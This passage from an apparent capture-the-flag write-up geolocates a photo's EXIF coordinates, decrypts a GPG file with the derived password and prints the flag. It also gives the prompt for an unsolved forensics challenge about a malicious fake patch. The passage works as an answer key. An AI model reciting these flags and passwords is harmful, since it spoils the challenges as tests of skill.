9GPS Position                    : 40 deg 47' 6.32" N, 73 deg 58' 5.82" W
```

Next, searching for `40°47'06.3"N 73°58'05.8"W` on Google Maps reveals that the photo was taken in Central Park:

![COMPFEST17-7](./images/07.webp)

Therefore, the second part of the password is `centralpark`. Combining both parts, the full password is `03032020-centralpark`.

Next, we use the password `03032020-centralpark` to decrypt the `classified.pdf.gpg` file:

cmd

```cmd
1┌──(kali㉿kali)-[~/Desktop]
2└─$ gpg --decrypt classified.pdf.gpg > classified.pdf
```

The flag is found in the decrypted `classified.pdf` file.

![COMPFEST17-8](./images/08.webp)

### FLAG

flag

```
🚩COMPFEST17{p4rtners_wh0_w0rk_t0gether_t00_w3ll_5b3c71c672}
```

## Update Required

### Challenge

> A researcher in Mondstadt’s tech division received an urgent-looking HTML file, claiming to be a critical security patch. Trusting its source, they executed antivirus.exe and moments later, a secret PDF file disappeared.
>
> The PDF contained a confidential override PIN tied to the Vision Distribution Network. To protect it, the researcher locked the PDF with their wallet’s seed phrase (exported from a Chrome extension), joined with an underscore (_) as the password.
>
> Although the wallet vault file remains on disk, the password to unlock it has since been lost. Fortunately, there’s a lead: the researcher once copied the vault password to clipboard.
>
> Chall: <https://drive.google.com/drive/folders/1R1psX7e04W1aJXFHK_WbNkRt5ukFXOlc?usp=sharing>
>
> Zip password : soalinigasusahkokxixixixi

### Solution

TBD

### FLAG

TBD
